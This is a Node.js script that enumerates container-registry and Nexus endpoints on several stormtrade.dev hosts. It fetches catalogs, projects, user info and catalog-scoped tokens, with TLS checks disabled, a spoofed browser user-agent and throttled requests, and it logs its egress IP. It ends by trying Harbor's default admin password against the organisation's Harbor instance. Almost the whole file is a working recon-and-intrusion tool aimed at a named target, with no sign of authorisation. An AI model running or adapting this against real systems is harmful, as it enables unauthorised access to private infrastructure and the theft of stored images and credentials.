const axios=require('axios');
const https=require('https');
const c=axios.create({timeout:15000,httpsAgent:new https.Agent({rejectUnauthorized:false}),validateStatus:()=>true,maxRedirects:0,headers:{'user-agent':'Mozilla/5.0'}});
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const probes=[
 ['registry.stormtrade.dev',['/v2/','/v2/_catalog','/v2/_catalog?n=100','/api/v2.0/systeminfo','/api/v2.0/projects','/api/v2.0/users/current','/service/token?service=harbor&scope=registry:catalog:*']],
 ['harbor.stormtrade.dev',['/v2/','/api/v2.0/systeminfo','/api/v2.0/projects','/api/v2.0/users/current']],
 ['docker.stormtrade.dev',['/v2/','/v2/_catalog','/']],
 ['push-docker.stormtrade.dev',['/v2/','/v2/_catalog','/']],
 ['registry-packages-proxy.stormtrade.dev',['/v2/','/v2/_catalog','/']],
 ['nexus.stormtrade.dev',['/service/rest/v1/status','/service/rest/v1/repositories','/service/rest/v1/assets?repository=maven-central','/']]
];
(async()=>{
 try{const e=await c.get('https://ifconfig.me');console.log('REG EGRESS',String(e.data).trim());}catch(e){console.log('REG EGRESS ERR',e.message);}
 for(const [h,ps] of probes){
  for(const p of ps){
   try{const r=await c.get('https://'+h+p);console.log('REG',h,p,'STATUS',r.status,'LEN',JSON.stringify(r.data||'').length,'AUTH',r.headers['www-authenticate']||'-','LOC',r.headers['location']||'-','BODY',JSON.stringify(r.data||'').slice(0,260));}
   catch(e){console.log('REG',h,p,'ERR',String(e.message).slice(0,120));}
   await sleep(3000);
  }
 }
 try{const r=await c.get('https://harbor.stormtrade.dev/api/v2.0/users/current',{auth:{username:'admin',password:'Harbor12345'}});console.log('REG harbor-default-admin STATUS',r.status,'BODY',JSON.stringify(r.data||'').slice(0,200));}catch(e){console.log('REG harbor-default-admin ERR',e.message);}
})();
